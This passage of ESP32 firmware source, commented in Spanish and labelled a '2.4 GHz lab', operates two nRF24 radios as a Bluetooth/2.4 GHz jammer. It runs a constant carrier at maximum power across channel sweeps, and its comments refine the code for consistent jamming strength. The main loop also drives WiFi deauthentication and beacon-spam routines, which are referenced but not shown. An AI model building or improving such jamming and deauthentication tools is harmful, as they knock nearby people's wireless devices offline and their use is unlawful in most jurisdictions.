  Serial.println("==================================");
}

void printBtStatus() {
  Serial.print("[ESTADO] Transmision BT/2.4GHz: ");
  Serial.println(btJammingActive ? "ACTIVA (JAMMING ON)" : "DETENIDA (IDLE / OFF)");
  Serial.print("[ESTADO] Modo seleccionado: ");
  Serial.println(btMode == 1 ? "MODO 1 (0-14)" : "MODO 2 (2-79)");
  Serial.print("[ESTADO] Canal actual: ");
  Serial.println(btChannel);
}

// Verifica si cada modulo nRF24 responde por SPI (isChipConnected lee un
// registro de solo-escritura/lectura conocido y compara, asi que si el chip
// no esta bien soldado o el bus esta mal cableado, devuelve false).
void printRadioStatus() {
  Serial.println("\n[ESTADO TARJETAS nRF24]");
  if (!radiosInitialized) {
    Serial.println("  Aviso: las radios aun no se han inicializado en esta sesion.");
    Serial.println("  Sal con 'z' y vuelve a entrar con 'b' para forzar la init.");
    return;
  }
  bool hspiOk = radioHSPI.isChipConnected();
  bool vspiOk = radioVSPI.isChipConnected();
  Serial.printf("  HSPI (Mod1) -> %s\n", hspiOk ? "OK (detectada y responde)" : "NO DETECTADA (revisar cableado/soldadura)");
  Serial.printf("  VSPI (Mod2) -> %s\n", vspiOk ? "OK (detectada y responde)" : "NO DETECTADA (revisar cableado/soldadura)");
}

void processBtLine(String line) {
  line.trim();
  if (line.length() == 0) return;

  for (size_t i = 0; i < line.length(); i++) {
    char cmd = line.charAt(i);
    switch (cmd) {
      case 'z':
      case 'Z':
        stopAllBt();
        currentMainMode = MAIN_MENU_SELECT;
        Serial.println("\n>>> REGRESANDO AL MENU PRINCIPAL <<<");
        Serial.println("Selecciona 'w' para WIFI o 'b' para BT.");
        return;
      case '1':
        // FIX (potencia inconsistente al apilar '1'/'2' sin 's' en medio):
        // startConstCarrier() de la libreria RF24 llama internamente a
        // toggleFeatures() CADA VEZ que se invoca (en nRF24L01+). Como
        // toggleFeatures() es un toggle de verdad, si se llama un numero
        // impar de veces sin pasar por un stop/reinit en medio, el
        // registro FEATURE queda en el estado contrario al esperado y el
        // truco interno de forzar 250kbps para la portadora continua no
        // se aplica igual -> barrido mas debil/ruidoso que la primera vez.
        // Por eso, si ya habia un barrido activo, lo detenemos y
        // reconfiguramos limpio (stopAllBt(), el mismo reinit completo
        // que usa 's') ANTES de arrancar el nuevo modo, en vez de apilar
        // un startConstCarrier() sobre otro ya en curso.
        if (btJammingActive) {
          stopAllBt();
        }
        btMode = 1;
        btJammingActive = true;
        // CORRECCION: la transmision solo arranca aqui, al elegir modo,
        // no automaticamente al inicializar las radios.
        if (radiosInitialized) {
          radioHSPI.startConstCarrier(RF24_PA_MAX, btChannel);
          radioVSPI.startConstCarrier(RF24_PA_MAX, btChannel);
        }
        Serial.println(">>> ACTIVO: Barrido BT/2.4GHz MODO 1 (canales 0-14) <<<");
        break;
      case '2':
        // Ver el comentario detallado junto al caso '1' de arriba: mismo
        // fix, para no apilar startConstCarrier() sobre un barrido ya activo.
        if (btJammingActive) {
          stopAllBt();
        }
        btMode = 2;
        btJammingActive = true;
        if (radiosInitialized) {
          radioHSPI.startConstCarrier(RF24_PA_MAX, btChannel);
          radioVSPI.startConstCarrier(RF24_PA_MAX, btChannel);
        }
        Serial.println(">>> ACTIVO: Barrido BT/2.4GHz MODO 2 (canales 2-79) <<<");
        break;
      case 's':
      case 'S':
        // CORRECCION: unificado con stopAllBt(), que ahora ademas de
        // detener la portadora constante hace un power-cycle logico de
        // los nRF24 para que el PROXIMO '1'/'2' vuelva a enganchar la PLL
        // (ver el comentario detallado sobre stopAllBt() mas arriba).
        stopAllBt();
        Serial.println(">>> DETENIDO: Barrido BT/2.4GHz APAGADO (OFF) <<<");
        break;
      case 'e':
      case 'E':
        // Ya no hace falta imprimir aqui: la linea de estado se imprime
        // automaticamente al final de CUALQUIER comando BT (ver el bloque
        // tras este for), igual que printWifiStatusLine() en WIFI. Se deja
        // el caso explicito solo para no romper el comando documentado.
        break;
      case 'r':
      case 'R':
        printRadioStatus();
        break;
      case 'm':
      case 'M':
        printBtMenu();
        break;
      default:
        Serial.print("Comando desconocido: ");
        Serial.println(cmd);
        printBtMenu();
        break;
    }
  }

  // FIX (barra de estado BT no se actualizaba sola): antes, printBtStatus()
  // solo se llamaba con 'e' o al entrar al menu BT por primera vez, asi que
  // el script Python (que solo cachea lo ultimo que recibio por [ESTADO])
  // se quedaba con el color/estado viejo hasta que pedias 'e' a mano. Ahora
  // se reimprime el estado al final de CUALQUIER comando BT (si seguimos
  // en modo BT, es decir que no se salio con 'z'), igual que ya hace
  // handleWifiCommand() con printWifiStatusLine() al final de cada comando
  // WIFI. Asi la barra de estado se actualiza sola en vivo tambien en BT.
  if (currentMainMode == MAIN_BT) {
    printBtStatus();
  }
}

void enterWifiMode() {
  stopAllBt();
  currentMainMode = MAIN_WIFI;
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true);
  Serial.println("\n>>> MODO WIFI ACTIVADO <<<");
  printWifiMenu();
}

void enterBtMode() {
  stopAllWifi();
  currentMainMode = MAIN_BT;
  Serial.println("\n>>> MODO BT / 2.4GHz ACTIVADO <<<");
  initRadiosOnce();
  printBtMenu();
  printBtStatus();
  printRadioStatus();
}

void processMainMenuLine(String line) {
  line.trim();
  if (line.length() == 0) return;
  char c = tolower(line.charAt(0));
  if (c == 'w') {
    enterWifiMode();
  } else if (c == 'b') {
    enterBtMode();
  } else {
    Serial.println("[AVISO] Elige 'w' para WIFI o 'b' para BT.");
  }
}

void setup() {
  esp_bt_controller_deinit();
  WiFi.mode(WIFI_OFF);

  // MEJORA: baudrate subido de 115200 a 921600 (8x) para que el volcado
  // de 'hex' tarde mucho menos. Recuerda cambiar BAUD en el script de
  // Python a 921600 tambien, o no se entenderan.
  Serial.begin(921600);
  delay(800);
  Serial.println("\n==========================================");
  Serial.println("      MENU PRINCIPAL - LAB 2.4 GHz");
  Serial.println("  [w] Modo WIFI");
  Serial.println("  [b] Modo BT / 2.4GHz");
  Serial.println("==========================================");
  Serial.print("Selecciona opcion (w / b): ");
}

void loop() {
  static String rxBuffer = "";
  while (Serial.available() > 0) {
    char c = Serial.read();
    if (c == '\n' || c == '\r') {
      if (rxBuffer.length() > 0) {
        if (currentMainMode == MAIN_MENU_SELECT) {
          processMainMenuLine(rxBuffer);
        } else if (currentMainMode == MAIN_WIFI) {
          handleWifiCommand(rxBuffer);
        } else if (currentMainMode == MAIN_BT) {
          processBtLine(rxBuffer);
        }
        rxBuffer = "";
      }
    } else {
      rxBuffer += c;
    }
  }

  if (currentMainMode == MAIN_WIFI) {
    stepAutoScan();
    stepAutoList();
    if (deauthRunning && (millis() - lastDeauthMs >= deauthIntervalMs)) {
      lastDeauthMs = millis();
      sendOneDeauthStep();
    }
    if (beaconSpamRunning && (millis() - lastBeaconMs >= beaconIntervalMs)) {
      lastBeaconMs = millis();
      sendOneBeaconStep();
    }
  } else if (currentMainMode == MAIN_BT && btJammingActive) {
    if (btMode == 1) {
      stepBtModeOne();
    } else {
      stepBtModeTwo();
    }
  }
}